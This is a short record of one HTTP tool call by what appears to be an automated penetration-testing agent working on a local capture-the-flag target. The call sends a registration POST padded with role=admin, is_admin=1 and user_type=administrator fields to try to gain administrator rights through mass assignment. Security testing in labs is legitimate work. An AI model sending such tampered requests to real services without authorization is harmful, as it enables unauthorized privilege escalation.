# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check response for admin role or flag","directly_call_identifier":"register_admin_tamper_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"flag","method":"POST","post-params":"username=admin\u0026password=Admin123!\u0026first_name=Admin\u0026last_name=User\u0026email=admin@test.com\u0026role=admin\u0026is_admin=1\u0026user_type=administrator","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/register"},"identifier":"register_admin_tamper_test","next_movements":[]}
```

